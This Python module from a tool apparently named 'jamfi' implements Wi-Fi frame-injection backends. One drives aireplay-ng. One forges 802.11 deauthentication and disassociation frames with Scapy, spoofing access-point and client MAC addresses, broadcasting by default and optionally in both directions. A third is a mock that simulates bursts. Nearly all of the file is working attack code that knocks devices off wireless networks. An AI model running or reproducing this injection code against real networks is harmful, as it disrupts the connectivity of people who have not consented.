"""Frame-injection backends: aireplay-ng, native Scapy radiotap crafting, and mock simulation."""

from __future__ import annotations

import logging
import time
from dataclasses import dataclass, field
from pathlib import Path
from threading import Event
from typing import Any, Protocol

from jamfi.engine.scheduler import TargetSpec
from jamfi.system.process import popen_group, terminate_group

log = logging.getLogger(__name__)


@dataclass
class BurstResult:
    bssid: str
    client_mac: str | None
    interface: str
    channel: int | None
    requested: int
    sent: int
    backend: str
    frame_type: str
    elapsed_s: float = 0.0
    error: str | None = None
    warnings: list[str] = field(default_factory=list)

    @property
    def ok(self) -> bool:
        return self.error is None and self.sent > 0


class InjectionBackend(Protocol):
    name: str

    def send_burst(
        self,
        interface: str,
        target: TargetSpec,
        count: int,
        *,
        frame_type: str = "deauth",
        reason_code: int = 7,
        interval_ms: int = 100,
        stop_event: Event | None = None,
    ) -> BurstResult: ...

    def close(self) -> None: ...


class AireplayBackend:
    name = "aireplay"

    def build_command(
        self,
        interface: str,
        target: TargetSpec,
        count: int,
        frame_type: str = "deauth",
    ) -> list[str]:
        flag = "--deauth" if frame_type == "deauth" else "--disassoc"
        cmd = ["aireplay-ng", flag, str(max(1, count)), "-a", target.bssid]
        if target.client_mac:
            cmd.extend(["-c", target.client_mac])
        cmd.append(interface)
        return cmd

    def send_burst(
        self,
        interface: str,
        target: TargetSpec,
        count: int,
        *,
        frame_type: str = "deauth",
        reason_code: int = 7,
        interval_ms: int = 100,
        stop_event: Event | None = None,
    ) -> BurstResult:
        start = time.monotonic()
        if not Path(f"/sys/class/net/{interface}").exists():
            return BurstResult(
                target.bssid,
                target.client_mac,
                interface,
                target.channel,
                count,
                0,
                self.name,
                frame_type,
                error=f"Interface {interface} disappeared (USB adapter reset or monitor VIF lost)",
            )
        cmd = self.build_command(interface, target, count, frame_type)
        # aireplay-ng emits bursts at ~64-128 pps depending on driver/ACKs; bound runtime generously.
        timeout = max(2.0, min(20.0, count / 32.0 + 2.0))
        try:
            proc = popen_group(cmd)
        except FileNotFoundError:
            return BurstResult(
                target.bssid,
                target.client_mac,
                interface,
                target.channel,
                count,
                0,
                self.name,
                frame_type,
                error="aireplay-ng not installed (sudo apt-get install aircrack-ng)",
            )

        deadline = start + timeout
        while proc.poll() is None and time.monotonic() < deadline:
            if stop_event is not None and stop_event.is_set():
                break
            time.sleep(0.02)
        if proc.poll() is None:
            terminate_group(proc, grace=0.5)

        elapsed = time.monotonic() - start
        rc = proc.returncode
        error = None
        sent = count
        if rc not in (0, None, -2) and not (stop_event and stop_event.is_set()):
            error = f"aireplay-ng exited with code {rc}"
            sent = 0
        return BurstResult(
            target.bssid,
            target.client_mac,
            interface,
            target.channel,
            count,
            sent,
            self.name,
            frame_type,
            elapsed_s=elapsed,
            error=error,
        )

    def close(self) -> None:
        return None


class ScapyBackend:
    name = "scapy"

    def __init__(self, *, bidirectional: bool = True, chunk_size: int = 8) -> None:
        self.bidirectional = bidirectional
        self.chunk_size = max(1, chunk_size)

    @staticmethod
    def build_frames(
        target: TargetSpec, *, frame_type: str = "deauth", reason_code: int = 7, bidirectional: bool = True
    ) -> list[Any]:
        from scapy.layers.dot11 import Dot11, Dot11Deauth, Dot11Disas, RadioTap

        payload = Dot11Deauth(reason=reason_code) if frame_type == "deauth" else Dot11Disas(reason=reason_code)
        dest = target.client_mac or "ff:ff:ff:ff:ff:ff"
        frames: list[Any] = [
            RadioTap()
            / Dot11(
                type=0, subtype=12 if frame_type == "deauth" else 10, addr1=dest, addr2=target.bssid, addr3=target.bssid
            )
            / payload
        ]
        if bidirectional and target.client_mac:
            payload2 = Dot11Deauth(reason=reason_code) if frame_type == "deauth" else Dot11Disas(reason=reason_code)
            frames.append(
                RadioTap()
                / Dot11(
                    type=0,
                    subtype=12 if frame_type == "deauth" else 10,
                    addr1=target.bssid,
                    addr2=target.client_mac,
                    addr3=target.bssid,
                )
                / payload2
            )
        return frames

    def send_burst(
        self,
        interface: str,
        target: TargetSpec,
        count: int,
        *,
        frame_type: str = "deauth",
        reason_code: int = 7,
        interval_ms: int = 100,
        stop_event: Event | None = None,
    ) -> BurstResult:
        start = time.monotonic()
        sent = 0
        try:
            from scapy.all import conf
            from scapy.sendrecv import sendp

            frames = self.build_frames(
                target, frame_type=frame_type, reason_code=reason_code, bidirectional=self.bidirectional
            )
            inter = max(0.0, interval_ms / 1000.0)
            while sent < count:
                if stop_event is not None and stop_event.is_set():
                    break
                chunk = min(self.chunk_size, count - sent)
                for frame in frames:
                    sendp(frame, iface=interface, count=chunk, inter=inter, verbose=0)
                sent += chunk
            # Keep static analyzers aware conf is intentionally imported to initialize scapy socket config
            _ = conf.iface
            return BurstResult(
                target.bssid,
                target.client_mac,
                interface,
                target.channel,
                count,
                sent,
                self.name,
                frame_type,
                elapsed_s=time.monotonic() - start,
            )
        except Exception as exc:  # noqa: BLE001 - Scapy raises varied socket/libpcap exceptions
            return BurstResult(
                target.bssid,
                target.client_mac,
                interface,
                target.channel,
                count,
                sent,
                self.name,
                frame_type,
                elapsed_s=time.monotonic() - start,
                error=f"Scapy injection failed on {interface}: {exc}",
            )

    def close(self) -> None:
        return None


class MockBackend:
    """Hardware-free backend: simulates transmission pacing and records bursts."""

    name = "mock"

    def __init__(self, *, packets_per_second: float = 200.0, realtime: bool = True) -> None:
        self.packets_per_second = max(1.0, packets_per_second)
        self.realtime = realtime
        self.history: list[BurstResult] = []

    def send_burst(
        self,
        interface: str,
        target: TargetSpec,
        count: int,
        *,
        frame_type: str = "deauth",
        reason_code: int = 7,
        interval_ms: int = 100,
        stop_event: Event | None = None,
    ) -> BurstResult:
        start = time.monotonic()
        duration = count / self.packets_per_second
        if self.realtime and duration > 0:
            deadline = start + duration
            while time.monotonic() < deadline:
                if stop_event is not None and stop_event.is_set():
                    break
                time.sleep(min(0.02, max(0.0, deadline - time.monotonic())))
        result = BurstResult(
            target.bssid,
            target.client_mac,
            interface,
            target.channel,
            count,
            count,
            self.name,
            frame_type,
            elapsed_s=time.monotonic() - start,
        )
        self.history.append(result)
        return result

    def close(self) -> None:
        return None


def create_backend(name: str, *, realtime_mock: bool = True) -> InjectionBackend:
    key = name.lower()
    if key == "aireplay":
        return AireplayBackend()
    if key == "scapy":
        return ScapyBackend()
    if key == "mock":
        return MockBackend(realtime=realtime_mock)
    raise ValueError(f"Unknown backend: {name}")
